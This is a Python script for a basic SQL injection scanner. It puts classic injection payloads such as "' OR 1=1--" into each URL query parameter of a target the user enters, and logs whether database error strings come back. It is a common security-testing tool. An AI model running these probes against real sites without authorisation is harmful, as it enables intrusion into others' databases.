import requests
import re
import time
import csv
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

SQL_PAYLOADS = [
    "'",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "'--",
    "' OR 1=1--"
]

SQL_ERRORS = [
    "sql syntax",
    "mysql",
    "warning",
    "unclosed quotation",
    "quoted string",
    "odbc",
    "sqlite",
    "syntax error"
]

LOG_FILE = "sql_scan_log.csv"

def is_sql_error(response_text):
    for error in SQL_ERRORS:
        if re.search(error, response_text, re.IGNORECASE):
            return True
    return False

def scan_url(url):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    if not params:
        print("No URL parameters found to test.")
        return

    vulnerable = False

    for param in params:
        for payload in SQL_PAYLOADS:
            test_params = params.copy()
            test_params[param] = payload

            test_query = urlencode(test_params, doseq=True)
            test_url = urlunparse(parsed._replace(query=test_query))

            try:
                response = requests.get(test_url, timeout=5)
                if is_sql_error(response.text):
                    vulnerable = True
                    print("Vulnerability detected in parameter:", param)
            except requests.RequestException:
                pass

            time.sleep(0.5)

    status = "VULNERABLE" if vulnerable else "NOT_VULNERABLE"
    log_result(url, status)
    print("Final Status:", status)

def log_result(url, status):
    with open(LOG_FILE, "a", newline="") as file:
        writer = csv.writer(file)
        writer.writerow([time.ctime(), url, status])

if __name__ == "__main__":
    target = input("Enter target URL with parameters: ").strip()
    scan_url(target)
